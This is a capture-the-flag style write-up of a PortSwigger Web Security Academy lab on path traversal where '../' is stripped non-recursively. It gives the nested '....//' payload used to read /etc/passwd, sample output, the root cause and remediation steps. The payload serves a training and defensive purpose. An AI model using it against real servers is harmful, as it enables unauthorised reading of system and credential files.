# Lab 10 — File path traversal, traversal sequences stripped non-recursively

**Category:** Path Traversal  
**Difficulty:** Practitioner  
**Status:** ✅ Solved

## Target
PortSwigger Web Security Academy  
https://portswigger.net/web-security/file-path-traversal/lab-sequences-stripped-non-recursively

## Vulnerability
Product images are served via `GET /image?filename=<file>`, which reads a file from the server's filesystem. The application blocks directory traversal by stripping `../` sequences, but does so **non-recursively** (only once). By nesting the sequence as `....//`, the inner `../` is removed and the remaining characters re-form a valid `../`, allowing traversal outside the image directory to read arbitrary files.

- **Endpoint:** `GET /image`
- **Parameter:** `filename`
- No authentication required.

## Steps

1. Loaded a product page; the image is fetched via `GET /image?filename=23.jpg`. Sent this request to Burp Repeater.
2. `filename=../../../etc/passwd` → blocked (the `../` sequences are stripped).
3. Bypassed the non-recursive stripping with nested sequences:
   ```
   GET /image?filename=....//....//....//etc/passwd HTTP/2
   ```
4. Send → Response: **200**, body contained `/etc/passwd`:
   ```
   root:x:0:0:root:/root:/bin/bash
   daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
   ...
   ```
   → lab **Solved**.

## Final Payload
```
filename=....//....//....//etc/passwd
```

## Result / Evidence
The server returned the contents of `/etc/passwd`, confirming arbitrary file read outside the web root.

Screenshot: screenshots/10_path_traversal_1_solved.png

## Root Cause
User input is used to build a filesystem path, and the sanitization (stripping `../`) runs only once and non-recursively. Nested sequences (`....//`) survive the single pass and re-form `../`.

## Remediation
- Avoid passing user input to filesystem APIs; map requests to IDs or an allow-list of known filenames.
- After building the path, canonicalize it (`realpath` / `Path.resolve`) and verify it stays within the intended base directory.
- Reject input containing path separators or traversal sequences; validate recursively, not once.![Uploading 10.png…]()
